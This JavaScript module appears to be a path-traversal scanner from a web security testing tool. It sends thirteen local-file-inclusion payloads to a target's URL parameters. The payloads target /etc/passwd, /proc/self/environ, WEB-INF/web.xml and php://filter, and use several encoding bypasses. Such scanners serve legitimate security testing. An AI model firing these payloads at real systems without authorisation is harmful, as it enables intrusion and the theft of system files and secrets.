const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanPathTraversal(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const params = [...parsed.searchParams.entries()];
    const fileParams = params.filter(([k]) => /file|path|page|doc|template|dir|folder|include|require|load|read|view|cat|download|resource|src|url|uri|name|fname|location/i.test(k));

    // Also use crawl-discovered params
    const allParamKeys = new Set(fileParams.map(([k]) => k));
    if (crawlData && crawlData.params) {
        for (const p of crawlData.params) {
            if (/file|path|page|doc|template|dir|include|load|read|view|download|resource|src|url|name|fname/i.test(p)) allParamKeys.add(p);
        }
    }
    if (params.length > 0) params.forEach(([k]) => allParamKeys.add(k));

    if (allParamKeys.size === 0) {
        results.push(makeResult('pathTraversal', 'No file-related params', 'info', 'Add params like ?file=test.txt&page=about'));
        return results;
    }

    const payloads = [
        { p: '../../../../etc/passwd', n: 'Unix passwd', sig: ['root:', 'bin:', 'nobody:'] },
        { p: '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts', n: 'Win hosts', sig: ['localhost', '127.0.0.1'] },
        { p: '....//....//....//etc/passwd', n: 'Double-dot bypass', sig: ['root:'] },
        { p: '..%252f..%252f..%252fetc/passwd', n: 'Double URL encode', sig: ['root:'] },
        { p: '..%c0%af..%c0%afetc/passwd', n: 'UTF-8 overlong', sig: ['root:'] },
        { p: '....\\\\....\\\\....\\\\etc/passwd', n: 'Backslash bypass', sig: ['root:'] },
        { p: '/etc/passwd%00.jpg', n: 'Null byte + ext', sig: ['root:'] },
        { p: 'php://filter/read=convert.base64-encode/resource=index', n: 'PHP filter', sig: ['PD', 'PCFET'] },
        { p: 'file:///etc/passwd', n: 'File protocol', sig: ['root:'] },
        { p: '/proc/self/environ', n: 'Proc environ', sig: ['PATH=', 'HOME='] },
        { p: '/proc/self/cmdline', n: 'Proc cmdline', sig: ['node', 'python', 'apache'] },
        { p: 'WEB-INF/web.xml', n: 'Java WEB-INF', sig: ['<web-app', 'servlet'] },
        { p: '....//WEB-INF/web.xml', n: 'Java traverse', sig: ['<web-app'] }
    ];

    for (const key of allParamKeys) {
        for (const { p, n, sig } of payloads) {
            try {
                const testUrl = new URL(targetUrl);
                testUrl.searchParams.set(key, p);
                const res = await fetchPage(testUrl.toString());
                results._requestLog.push(logRequest('GET', testUrl.toString(), res.status, res._elapsed, `lfi:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';
                for (const s of sig) {
                    if (body.includes(s)) {
                        results.push(makeResult('pathTraversal', `LFI: ${key} (${n})`, 'critical',
                            `Path traversal confirmed! Signature "${s}" found in response.`, { parameter: key, payload: n }));
                        break;
                    }
                }
            } catch { }
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('pathTraversal', `No path traversal in ${allParamKeys.size} param(s)`, 'info', `Tested ${payloads.length} payloads.`));
    }
    return results;
}
module.exports = { scanPathTraversal };
